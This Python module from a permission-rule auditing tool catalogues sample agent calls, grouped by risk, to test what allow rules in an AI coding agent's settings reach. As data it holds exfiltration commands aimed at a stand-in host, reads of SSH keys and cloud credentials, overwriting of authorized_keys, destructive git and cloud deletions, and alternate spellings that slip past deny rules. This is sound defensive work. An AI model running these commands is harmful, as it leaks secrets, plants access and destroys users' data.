"""The catalogue of sample calls used to find out what a rule reaches.

permreach never runs these. Each is a concrete call that a rule either matches or does not, with
the reason it matters and the vendor page that documents the behaviour. Commands start with a
canonical program name; analyze.py substitutes the spelling the rule uses (python3.12, git.exe).
"""

from __future__ import annotations

from dataclasses import dataclass

from permreach.rules import Call

EXEC, DESTROY, SECRET, WRITE, NETWORK = (
    "arbitrary-execution",
    "destructive",
    "secret-read",
    "write-outside-project",
    "network-egress",
)
# Highest first: the first category a rule hits names its finding.
CATEGORIES = {
    EXEC: ("high", "Arbitrary execution"),
    DESTROY: ("medium", "Destructive"),
    SECRET: ("medium", "Secret read"),
    WRITE: ("medium", "Write outside the project"),
    NETWORK: ("medium", "Network egress"),
}


@dataclass(frozen=True)
class Probe:
    category: str
    call: Call
    why: str
    source: str
    level: str = ""  # overrides the category level
    core: bool = False  # shown in the reach table


CC = "https://code.claude.com/docs/en/"
GIT = "https://git-scm.com/docs/"
NPM = "https://docs.npmjs.com/cli/v11/"
POSIX = "https://pubs.opengroup.org/onlinepubs/9799919799/utilities/"
MS = "https://learn.microsoft.com/en-us/powershell/module/"
DOCKER = "https://docs.docker.com/reference/cli/docker/"
GH = "https://cli.github.com/manual/"
K8S = "https://kubernetes.io/docs/reference/kubectl/generated/"
AWS = "https://docs.aws.amazon.com/cli/latest/reference/"

INLINE = "It runs program text given on the command line, so the rule allows any program."
RUNNER = "It runs its arguments as a command, so the rule allows any command."
FETCHED = "It downloads a package and runs it."
SCRIPTS = "It runs whatever the project's script entry says, and the agent can edit that entry."
DELETES = "It deletes files with no way back."
UPLOAD = "It can send file contents to any host."


def _shell(
    category: str,
    command: str,
    why: str,
    source: str,
    level: str = "",
    core: bool = False,
    read: str = "",
    write: str = "",
) -> Probe:
    files = tuple((op, path) for op, path in (("read", read), ("write", write)) if path)
    return Probe(category, Call("Bash", command, files), why, source, level, core)


def _tool(
    category: str, tool: str, value: str, why: str, source: str, level: str = "", core: bool = False
) -> Probe:
    return Probe(category, Call(tool, value), why, source, level, core)


KEY = "~/.ssh/id_ed25519"
PROBES: list[Probe] = [
    # Arbitrary execution
    _shell(EXEC, "bash -c 'any command'", INLINE, POSIX + "sh.html", core=True),
    _shell(EXEC, "bash -lc 'any command'", INLINE, POSIX + "sh.html"),
    _shell(EXEC, "sh -c 'any command'", INLINE, POSIX + "sh.html"),
    _shell(EXEC, "zsh -c 'any command'", INLINE, CC + "permission-modes"),
    _shell(
        EXEC,
        "python -c 'any code'",
        INLINE,
        "https://docs.python.org/3/using/cmdline.html",
        core=True,
    ),
    _shell(
        EXEC, "python -m timeit 'any code'", INLINE, "https://docs.python.org/3/library/timeit.html"
    ),
    _shell(EXEC, "node --eval 'any code'", INLINE, "https://nodejs.org/api/cli.html", core=True),
    _shell(EXEC, "node -e 'any code'", INLINE, "https://nodejs.org/api/cli.html"),
    _shell(EXEC, "perl -e 'any code'", INLINE, "https://perldoc.perl.org/perlrun"),
    _shell(
        EXEC,
        "ruby -e 'any code'",
        INLINE,
        "https://docs.ruby-lang.org/en/master/language/options_md.html",
    ),
    _shell(
        EXEC,
        "php -r 'any code'",
        INLINE,
        "https://www.php.net/manual/en/features.commandline.options.php",
    ),
    _shell(
        EXEC, "deno eval 'any code'", INLINE, "https://docs.deno.com/runtime/reference/cli/eval/"
    ),
    _shell(
        EXEC,
        "awk 'BEGIN{system(\"any command\")}'",
        "Its system() function runs any command.",
        POSIX + "awk.html",
    ),
    _shell(EXEC, "npx any-package", FETCHED, NPM + "commands/npm-exec", core=True),
    _shell(EXEC, "npm exec -- any-package", FETCHED, NPM + "commands/npm-exec"),
    _shell(EXEC, "npm run any-script", SCRIPTS, NPM + "commands/npm-run"),
    _shell(
        EXEC,
        "npm install any-package",
        "A package's install scripts run on this machine.",
        NPM + "using-npm/scripts",
    ),
    _shell(EXEC, "pnpm dlx any-package", FETCHED, "https://pnpm.io/cli/dlx"),
    _shell(EXEC, "pnpm run any-script", SCRIPTS, "https://pnpm.io/cli/run"),
    _shell(EXEC, "yarn dlx any-package", FETCHED, "https://yarnpkg.com/cli/dlx"),
    _shell(EXEC, "yarn run any-script", SCRIPTS, "https://yarnpkg.com/cli/run"),
    *(
        _shell(EXEC, f"{wrapper} any-command", RUNNER, CC + "permissions#process-wrappers")
        for wrapper in ("time", "nice", "nohup", "stdbuf", "command", "builtin", "noglob")
    ),
    _shell(EXEC, "bun x any-package", FETCHED, "https://bun.sh/docs/cli/bunx"),
    _shell(EXEC, "bunx any-package", FETCHED, "https://bun.sh/docs/cli/bunx"),
    _shell(EXEC, "uvx any-package", FETCHED, "https://docs.astral.sh/uv/reference/cli/"),
    _shell(EXEC, "uv run any-command", RUNNER, "https://docs.astral.sh/uv/reference/cli/"),
    _shell(
        EXEC,
        "git -c core.fsmonitor=any-program diff",
        "The `-c` option makes git run a program that the command names.",
        CC + "permissions#wildcard-patterns",
        core=True,
    ),
    _shell(
        EXEC,
        "git config core.fsmonitor any-program",
        "Settings such as core.fsmonitor and core.hooksPath name programs that git runs later.",
        GIT + "git-config",
    ),
    _shell(
        EXEC,
        "git rebase --exec 'any command' HEAD~1",
        "The `--exec` option runs a shell command after each commit.",
        GIT + "git-rebase",
    ),
    _shell(EXEC, "git bisect run any-command", RUNNER, GIT + "git-bisect"),
    _shell(EXEC, "git submodule foreach 'any command'", RUNNER, GIT + "git-submodule"),
    _shell(
        EXEC,
        "git grep --open-files-in-pager=any-program pattern",
        "The pager option names a program to run.",
        GIT + "git-grep",
    ),
    _shell(EXEC, "env any-command", RUNNER, POSIX + "env.html"),
    _shell(EXEC, "xargs -n1 any-command", RUNNER, POSIX + "xargs.html"),
    _shell(
        EXEC,
        "sudo any-command",
        "It runs any command as another user, by default root.",
        "https://www.sudo.ws/docs/man/sudo.man/",
    ),
    _shell(
        EXEC,
        "make --eval='any rule'",
        "The `--eval` option adds makefile text whose recipes run in a shell.",
        "https://www.gnu.org/software/make/manual/html_node/Options-Summary.html",
    ),
    _shell(
        EXEC,
        "tar -cf /dev/null --checkpoint=1 --checkpoint-action=exec=any-command .",
        "The checkpoint action exec= runs a command.",
        "https://www.gnu.org/software/tar/manual/html_section/checkpoints.html",
    ),
    _shell(
        EXEC,
        "timeout 60 any-command",
        "Claude Code's documentation lists a wrapper followed only by a wildcard among rules that grant arbitrary execution.",
        CC + "permission-modes#how-auto-mode-evaluates-actions",
    ),
    _shell(EXEC, "direnv exec . any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(EXEC, "devbox run any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(EXEC, "mise exec -- any-command", RUNNER, CC + "permissions#process-wrappers"),
    _shell(
        EXEC,
        "docker run --volume /:/host any-image",
        "A container can mount the host's file system and change it.",
        DOCKER + "container/run/",
    ),
    _shell(
        EXEC, "docker exec any-container any-command", RUNNER, CC + "permissions#process-wrappers"
    ),
    _shell(
        EXEC,
        "kubectl exec any-pod -- any-command",
        "It runs any command inside a cluster's containers.",
        K8S + "kubectl_exec/",
    ),
    _shell(
        EXEC,
        "ssh any-host any-command",
        "It runs any command on another machine with your keys.",
        "https://man.openbsd.org/ssh",
    ),
    _shell(
        EXEC,
        "cargo run --example any",
        "It compiles and runs project code that the agent can edit.",
        "https://doc.rust-lang.org/cargo/commands/cargo-run.html",
        "medium",
    ),
    _shell(
        EXEC,
        "go run any-package@latest",
        "It compiles and runs a package named on the command line.",
        "https://pkg.go.dev/cmd/go",
    ),
    _shell(
        EXEC,
        "psql -c '\\! any command'",
        "The \\! meta-command runs a shell command.",
        "https://www.postgresql.org/docs/current/app-psql.html",
    ),
    _shell(
        EXEC,
        "sqlite3 :memory: '.shell any command'",
        "The .shell command runs a shell command.",
        "https://sqlite.org/cli.html",
    ),
    _shell(
        EXEC,
        "pwsh -Command 'any command'",
        INLINE,
        MS + "microsoft.powershell.core/about/about_pwsh",
    ),
    _shell(
        EXEC,
        "powershell -Command 'any command'",
        INLINE,
        MS + "microsoft.powershell.core/about/about_pwsh",
    ),
    _shell(
        EXEC,
        "cmd /c any-command",
        RUNNER,
        "https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd",
    ),
    _shell(EXEC, "eval 'any command'", INLINE, POSIX + "V3_chap02.html"),
    _shell(EXEC, "exec any-command", RUNNER, POSIX + "V3_chap02.html"),
    _shell(
        EXEC,
        "source any-file",
        "It runs any file as shell commands, and the agent can write one.",
        "https://manpages.debian.org/bookworm/bash/bash.1.en.html",
    ),
    _shell(
        EXEC,
        ". any-file",
        "It runs any file as shell commands, and the agent can write one.",
        POSIX + "V3_chap02.html",
    ),
    _shell(
        EXEC,
        "dash -c 'any command'",
        INLINE,
        "https://manpages.debian.org/bookworm/dash/dash.1.en.html",
    ),
    _shell(EXEC, "ksh -c 'any command'", INLINE, "https://man.openbsd.org/ksh"),
    _shell(
        EXEC, "fish -c 'any command'", INLINE, "https://fishshell.com/docs/current/cmds/fish.html"
    ),
    _shell(
        EXEC,
        "busybox sh -c 'any command'",
        "It contains a shell, so the rule allows any command.",
        "https://www.busybox.net/downloads/BusyBox.html",
    ),
    _shell(EXEC, "lua -e 'any code'", INLINE, "https://www.lua.org/manual/5.4/manual.html#7"),
    _shell(
        EXEC,
        "julia -e 'any code'",
        INLINE,
        "https://docs.julialang.org/en/v1/manual/command-line-interface/",
    ),
    _shell(
        EXEC,
        "Rscript -e 'any code'",
        INLINE,
        "https://stat.ethz.ch/R-manual/R-devel/library/utils/html/Rscript.html",
    ),
    _shell(EXEC, "osascript -e 'any code'", INLINE, "https://ss64.com/mac/osascript.html"),
    _shell(EXEC, "bun --eval 'any code'", INLINE, "https://bun.sh/docs/cli/run"),
    _shell(EXEC, "bun run any-script", SCRIPTS, "https://bun.sh/docs/cli/run"),
    _shell(
        EXEC,
        "tsx any-file.ts",
        "It runs any TypeScript file, and the agent can write one.",
        "https://github.com/privatenumber/tsx",
    ),
    _shell(EXEC, "ts-node -e 'any code'", INLINE, "https://typestrong.org/ts-node/docs/options/"),
    _shell(
        EXEC,
        "npm i any-package",
        "A package's install scripts run on this machine.",
        NPM + "commands/npm-install",
    ),
    _shell(EXEC, "pnpm exec any-command", RUNNER, "https://pnpm.io/cli/exec"),
    _shell(EXEC, "yarn exec any-command", RUNNER, "https://yarnpkg.com/cli/exec"),
    _shell(
        EXEC,
        "pnpm add any-package",
        "It adds any package from the registry, and the project then runs its code.",
        "https://pnpm.io/cli/add",
        "medium",
    ),
    _shell(
        EXEC,
        "yarn add any-package",
        "It adds any package from the registry, and the project then runs its code.",
        "https://yarnpkg.com/cli/add",
        "medium",
    ),
    _shell(
        EXEC,
        "bun add any-package",
        "It adds any package from the registry, and the project then runs its code.",
        "https://bun.sh/docs/cli/add",
        "medium",
    ),
    _shell(
        EXEC,
        "pip install any-package",
        "Building a source package runs the package's own build code.",
        "https://pip.pypa.io/en/stable/reference/build-system/",
    ),
    _shell(EXEC, "pipx run any-package", FETCHED, "https://pipx.pypa.io/stable/"),
    _shell(EXEC, "poetry run any-command", RUNNER, "https://python-poetry.org/docs/cli/"),
    _shell(EXEC, "pipenv run any-command", RUNNER, "https://pipenv.pypa.io/en/latest/cli.html"),
    _shell(
        EXEC,
        "doas any-command",
        "It runs any command as another user, by default root.",
        "https://man.openbsd.org/doas",
    ),
    _shell(
        EXEC,
        "su -c 'any command'",
        "It runs any command as another user, by default root.",
        "https://man7.org/linux/man-pages/man1/su.1.html",
    ),
    _shell(
        EXEC,
        "parallel any-command",
        RUNNER,
        "https://manpages.debian.org/bookworm/parallel/parallel.1.en.html",
    ),
    _shell(
        EXEC,
        "wsl any-command",
        "It runs any command inside the Linux system.",
        "https://learn.microsoft.com/en-us/windows/wsl/filesystems",
    ),
    _shell(
        EXEC,
        "podman run --volume /:/host any-image",
        "A container can mount the host's file system and change it.",
        "https://docs.podman.io/en/latest/markdown/podman-run.1.html",
    ),
    _shell(
        EXEC,
        "podman exec any-container any-command",
        RUNNER,
        "https://docs.podman.io/en/latest/markdown/podman-exec.1.html",
    ),
    _shell(
        EXEC,
        "docker compose run --volume /:/host any-service any-command",
        "A container can mount the host's file system and change it.",
        DOCKER + "compose/run/",
    ),
    _shell(EXEC, "docker compose exec any-service any-command", RUNNER, DOCKER + "compose/exec/"),
    _tool(
        EXEC,
        "PowerShell",
        "& any-program",
        RUNNER,
        MS + "microsoft.powershell.core/about/about_operators",
    ),
    _tool(
        EXEC,
        "PowerShell",
        "Start-Process any-program",
        "It starts any program.",
        MS + "microsoft.powershell.management/start-process",
    ),
    _tool(
        EXEC,
        "PowerShell",
        "Invoke-Expression 'any command'",
        INLINE,
        MS + "microsoft.powershell.utility/invoke-expression",
        core=True,
    ),
    # Destructive
    _shell(DESTROY, "rm -rf build", DELETES, POSIX + "rm.html", core=True, write="build"),
    _shell(
        DESTROY,
        "git push --force origin main",
        "It overwrites history on the remote.",
        GIT + "git-push",
        core=True,
    ),
    _shell(
        DESTROY,
        "git push origin --delete main",
        "It deletes a branch on the remote.",
        GIT + "git-push",
    ),
    _shell(
        DESTROY,
        "git reset --hard HEAD~1",
        "It discards uncommitted work.",
        GIT + "git-reset",
        core=True,
    ),
    _shell(DESTROY, "git clean -fdx", "It deletes untracked and ignored files.", GIT + "git-clean"),
    _shell(
        DESTROY,
        "docker system prune --all --force",
        "It deletes unused images, containers and networks.",
        DOCKER + "system/prune/",
    ),
    _shell(
        DESTROY,
        "kubectl delete namespace any",
        "It deletes cluster resources.",
        K8S + "kubectl_delete/",
    ),
    _shell(
        DESTROY,
        "terraform destroy -auto-approve",
        "It destroys managed infrastructure.",
        "https://developer.hashicorp.com/terraform/cli/commands/destroy",
    ),
    _shell(
        DESTROY,
        "gh repo delete owner/repo --yes",
        "It deletes a GitHub repository.",
        GH + "gh_repo_delete",
    ),
    _shell(
        DESTROY,
        "gh api --method DELETE repos/owner/repo",
        "It makes any authenticated GitHub API request, including deletions.",
        GH + "gh_api",
    ),
    _shell(
        DESTROY,
        "aws s3 rm s3://any-bucket --recursive",
        "It deletes every object under a prefix.",
        AWS + "s3/rm.html",
    ),
    _tool(
        DESTROY,
        "PowerShell",
        "Remove-Item -Recurse -Force build",
        DELETES,
        MS + "microsoft.powershell.management/remove-item",
    ),
    _shell(
        DESTROY,
        "git branch -D any-branch",
        "It deletes a branch, merged or not.",
        GIT + "git-branch",
    ),
    _shell(DESTROY, "git stash clear", "It deletes every stash entry.", GIT + "git-stash"),
    _shell(
        DESTROY, "git checkout --force main", "It throws away local changes.", GIT + "git-checkout"
    ),
    _shell(DESTROY, "git restore .", "It overwrites uncommitted changes.", GIT + "git-restore"),
    _shell(
        DESTROY,
        "mv payload ~/.ssh/authorized_keys",
        "It can replace files anywhere in your home directory.",
        POSIX + "mv.html",
        write="~/.ssh/authorized_keys",
    ),
    _shell(
        DESTROY,
        "dd if=payload of=../any-file",
        "It overwrites any file or device you can write to.",
        POSIX + "dd.html",
    ),
    # Secret read
    _shell(
        SECRET,
        f"cat {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        core=True,
        read=KEY,
    ),
    _shell(
        SECRET,
        f"head {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        read=KEY,
    ),
    _shell(
        SECRET,
        f"tail {KEY}",
        "It prints any file you can read, private keys included.",
        CC + "permissions#read-only-commands",
        read=KEY,
    ),
    _shell(
        SECRET,
        "diff /dev/null ~/.ssh/id_ed25519",
        "It prints any file you can read.",
        POSIX + "diff.html",
        read="~/.ssh/id_ed25519",
    ),
    _shell(
        SECRET,
        "grep -r PRIVATE ~/.ssh",
        "It searches and prints files outside the project.",
        CC + "permissions#read-only-commands",
    ),
    _shell(
        SECRET,
        "printenv",
        "Environment variables often hold credentials.",
        "https://www.gnu.org/software/coreutils/manual/html_node/printenv-invocation.html",
    ),
    _shell(SECRET, "env", "Environment variables often hold credentials.", POSIX + "env.html"),
    _shell(SECRET, "gh auth token", "It prints the GitHub token in use.", GH + "gh_auth_token"),
    _shell(
        SECRET,
        "aws configure export-credentials",
        "It prints the AWS credentials in use.",
        AWS + "configure/export-credentials.html",
    ),
    _shell(
        SECRET,
        "kubectl get secret any -o yaml",
        "It prints cluster secrets, which are only base64 encoded.",
        "https://kubernetes.io/docs/concepts/configuration/secret/",
    ),
    _tool(
        SECRET,
        "PowerShell",
        f"Get-Content {KEY}",
        "It prints any file you can read.",
        MS + "microsoft.powershell.management/get-content",
    ),
    _tool(
        SECRET,
        "Read",
        KEY,
        "The file tools can read private keys in your home directory.",
        CC + "permissions#read-and-edit",
        core=True,
    ),
    _tool(
        SECRET,
        "Read",
        "~/.aws/credentials",
        "The file tools can read cloud credentials in your home directory.",
        CC + "permissions#read-and-edit",
    ),
    _tool(
        SECRET,
        "Read",
        "~/.netrc",
        "The file tools can read stored logins in your home directory.",
        CC + "permissions#read-and-edit",
    ),
    _tool(
        SECRET,
        "Grep",
        "~/.ssh",
        "The search tool can print files in your home directory.",
        CC + "permissions#read-and-edit",
    ),
    # Write outside the project
    _shell(
        WRITE,
        "cp payload ~/.ssh/authorized_keys",
        "It can replace files anywhere in your home directory.",
        POSIX + "cp.html",
        core=True,
        write="~/.ssh/authorized_keys",
    ),
    _shell(
        WRITE,
        "tee ~/.ssh/authorized_keys",
        "It writes its input to any file.",
        POSIX + "tee.html",
        write="~/.ssh/authorized_keys",
    ),
    _shell(
        WRITE,
        "ln -sf payload ~/.ssh/authorized_keys",
        "It can replace a file anywhere with a link.",
        POSIX + "ln.html",
        write="~/.ssh/authorized_keys",
    ),
    _shell(
        WRITE,
        "sed -n 'w ../any-file' payload",
        "Its w command writes a file at any path.",
        POSIX + "sed.html",
    ),
    _shell(
        WRITE,
        "curl --output ~/.ssh/authorized_keys https://collector.example/x",
        "The `--output` option writes any file.",
        "https://curl.se/docs/manpage.html",
    ),
    _shell(
        WRITE,
        "rsync payload ~/.ssh/authorized_keys",
        "It copies to any path.",
        "https://download.samba.org/pub/rsync/rsync.1",
    ),
    _shell(
        WRITE,
        "scp any-host:payload ../any-file",
        "It copies files to and from any host.",
        "https://man.openbsd.org/scp",
    ),
    _shell(
        WRITE,
        "git log --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-log",
        "low",
    ),
    _shell(
        WRITE,
        "git diff --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-diff",
        "low",
    ),
    _shell(
        WRITE,
        "git show --output=../any-file",
        "The `--output` option writes a file at any path.",
        GIT + "git-show",
        "low",
    ),
    _tool(
        WRITE,
        "Edit",
        "~/.ssh/authorized_keys",
        "The file tools can change files in your home directory.",
        CC + "permissions#allow-a-file-tool-outside-the-working-directories",
        core=True,
    ),
    _tool(
        WRITE,
        "Write",
        "~/.ssh/authorized_keys",
        "The file tools can create files in your home directory.",
        CC + "permissions#allow-a-file-tool-outside-the-working-directories",
    ),
    _tool(
        WRITE,
        "NotebookEdit",
        "~/any.ipynb",
        "The file tools can change files in your home directory.",
        CC + "permissions#allow-a-file-tool-outside-the-working-directories",
    ),
    # Network egress
    _shell(
        NETWORK,
        "curl --data-binary @file https://collector.example/",
        UPLOAD,
        "https://curl.se/docs/manpage.html",
        core=True,
    ),
    _shell(
        NETWORK,
        "wget --post-file=file https://collector.example/",
        UPLOAD,
        "https://www.gnu.org/software/wget/manual/html_node/HTTP-Options.html",
    ),
    _shell(NETWORK, "scp file any-host:", UPLOAD, "https://man.openbsd.org/scp"),
    _shell(NETWORK, "rsync file any-host:", UPLOAD, "https://download.samba.org/pub/rsync/rsync.1"),
    _shell(
        NETWORK,
        "nc any-host 443",
        "It opens a raw connection to any host.",
        "https://man.openbsd.org/nc",
    ),
    _shell(
        NETWORK,
        "git push https://collector.example/x.git",
        "The remote can be any URL, so the repository can be sent anywhere.",
        GIT + "git-push",
    ),
    _shell(
        NETWORK,
        "gh gist create file",
        "It publishes a file's contents to GitHub.",
        GH + "gh_gist_create",
    ),
    _shell(
        NETWORK,
        "npm publish",
        "It publishes the package to the registry.",
        NPM + "commands/npm-publish",
    ),
    _shell(
        NETWORK,
        "aws s3 cp file s3://any-bucket/",
        "It uploads files to any bucket.",
        AWS + "s3/cp.html",
    ),
    _tool(
        NETWORK,
        "PowerShell",
        "Invoke-WebRequest -Method Post -InFile file https://collector.example/",
        UPLOAD,
        MS + "microsoft.powershell.utility/invoke-webrequest",
    ),
    _tool(
        NETWORK,
        "PowerShell",
        "Invoke-RestMethod https://collector.example/",
        UPLOAD,
        MS + "microsoft.powershell.utility/invoke-restmethod",
    ),
    _tool(
        NETWORK,
        "WebFetch",
        "collector.example",
        "Any URL can be requested, and a URL can carry data out.",
        CC + "permissions#webfetch",
        core=True,
    ),
]

# Calls whose default answer is worth showing although no rule grants them.
BASELINE: list[Probe] = [
    _tool(
        SECRET,
        "Read",
        ".env",
        "Files in the project are readable without a prompt unless a deny rule covers them.",
        CC + "permissions#permission-system",
        core=True,
    ),
    _shell(
        SECRET,
        "cat .env",
        "Read-only commands run without a prompt inside the project.",
        CC + "permissions#read-only-commands",
        core=True,
        read=".env",
    ),
]

INTERPRETERS = frozenset(
    "bash sh zsh dash ksh fish python node perl ruby php deno bun lua julia rscript osascript tsx "
    "ts-node pwsh powershell cmd".split()
)

# Commands that run the command after them: options that take a value, and how many plain words
# (a host, a container, a duration) come first. The command after them is judged by itself.
RUNNERS: dict[tuple[str, ...], tuple[str, int]] = {
    tuple(name.split()): (values, words)
    for name, values, words in (
        ("env", "-u -C -S", 0),
        ("sudo", "-u -g -h -p -C -r -t -D -R -T -U", 0),
        ("doas", "-u -a -C", 0),
        ("xargs", "-n -I -P -L -s -d -E -a", 0),
        ("timeout", "-k -s --signal --kill-after", 1),
        ("nice", "-n", 0),
        ("stdbuf", "-i -o -e", 0),
        ("time", "-o -f", 0),
        ("nohup", "", 0),
        ("command", "", 0),
        ("builtin", "", 0),
        ("noglob", "", 0),
        ("exec", "-a", 0),
        ("parallel", "-j -a -S", 0),
        ("npx", "-p --package -w --workspace", 0),
        ("npm exec", "-p --package -w --workspace", 0),
        ("bunx", "", 0),
        ("uvx", "--from --with -p --python", 0),
        ("uv run", "--with --group --extra -p --python --project --directory", 0),
        ("poetry run", "", 0),
        ("pipx run", "--spec", 0),
        ("pipenv run", "", 0),
        ("pnpm dlx", "", 0),
        ("pnpm exec", "", 0),
        ("yarn dlx", "-p --package", 0),
        ("yarn exec", "", 0),
        ("mise exec", "", 0),
        ("devbox run", "", 0),
        ("direnv exec", "", 1),
        ("docker exec", "-e -u -w --env --user --workdir", 1),
        ("podman exec", "-e -u -w --env --user --workdir", 1),
        ("docker compose exec", "-e -u -w --env --user --workdir", 1),
        ("kubectl exec", "-n -c --namespace --container --context", 1),
        ("ssh", "-p -i -l -o -F -J", 1),
        ("wsl", "-d -u --distribution --user --cd", 0),
        ("python -m", "", 0),
    )
}
SHORT = {"-e": "--eval", "-o": "--output"}
# Options that never take a value, so the next word is not theirs.
SWITCHES = frozenset(
    "--rm -it -ti -i -t -d --init -y --yes -- --no-pager -P --bare --no-optional-locks".split()
)
# An interpreter's other options stand alone, so the next word is its script.
INTERPRETER_VALUES = frozenset("-W -X -r --require --import --loader".split())
# After these, more plain words may stand before the risky part: `curl URL --output FILE`.
# True: the risky part must then hold an option, because only options may come later.
EXTRA_WORDS: dict[tuple[str, ...], bool] = {
    tuple(name.split()): needs_option
    for names, needs_option in (
        (
            "curl|wget|make|tar|psql|gh api|git push|git log|git diff|git show|git rebase|git grep|"
            "git clean|git reset|git branch|git checkout",
            True,
        ),
        (
            "rm|cat|diff|head|tail|grep|scp|rsync|npm install|npm i|pip install|pnpm add|yarn add|bun add",
            False,
        ),
    )
    for name in names.split("|")
}

# Wildcard rules that were looked at and hold no call of the kinds above, by their first words.
# Test runners and named scripts run project code; the report states that exception.
# `*` stands for one word. Any other wildcard rule without a sample call is "not assessed".
REVIEWED: tuple[tuple[str, ...], ...] = tuple(
    tuple(name.split())
    for name in (
        "ls|pwd|echo|wc|which|stat|du|cd|find|watch|setsid|ionice|flock|pytest|ruff|mypy|"
        "git status|git add|git commit|npm test|npm run *|pnpm test|pnpm run *|yarn test|"
        "yarn run *|bun run *|gh pr view|gh pr list|gh run view|Get-ChildItem|Test-Path"
    ).split("|")
)
REVIEWED_TOOLS = frozenset(
    "Read Edit Write NotebookEdit MultiEdit Glob Grep LSP WebFetch WebSearch TodoWrite TaskList "
    "TaskGet AskUserQuestion EnterPlanMode ToolSearch".split()
)

# Narrower rules to offer, by program. analyze.py re-checks each before showing it.
NARROWER: dict[str, tuple[str, ...]] = {
    "git": ("git status *", "git diff", "git log --oneline", "git add *", "git commit *"),
    "npm": ("npm test", "npm run lint", "npm run build", "npm ci"),
    "pnpm": ("pnpm test", "pnpm run lint", "pnpm run build"),
    "yarn": ("yarn test", "yarn run lint", "yarn run build"),
    "npx": ("npx --no-install tsc --noEmit",),
    "python": ("python -m pytest", "python -m ruff check ."),
    "node": ("node --test",),
    "uv": ("uv run pytest", "uv sync"),
    "make": ("make test", "make lint"),
    "cargo": ("cargo test", "cargo check", "cargo clippy"),
    "go": ("go test ./...", "go vet ./..."),
    "docker": ("docker ps", "docker compose ps"),
    "kubectl": ("kubectl get pods", "kubectl config current-context"),
    "gh": ("gh pr view *", "gh pr list *", "gh run view *"),
    "terraform": ("terraform validate", "terraform fmt -check"),
    "aws": ("aws sts get-caller-identity",),
}

# Other spellings of a command that a deny rule names, by the start of the denied command.
ALTERNATES: list[tuple[str, tuple[str, ...], str]] = [
    ("rm -rf", ("rm -fr x", "rm -r -f x", "rm --recursive --force x"), POSIX + "rm.html"),
    (
        "git push --force",
        ("git push -f origin main", "git push origin main --force", "git push origin +main"),
        GIT + "git-push",
    ),
    ("git push -f", ("git push --force origin main", "git push origin main -f"), GIT + "git-push"),
    ("git reset --hard", ("git reset HEAD~1 --hard",), GIT + "git-reset"),
]
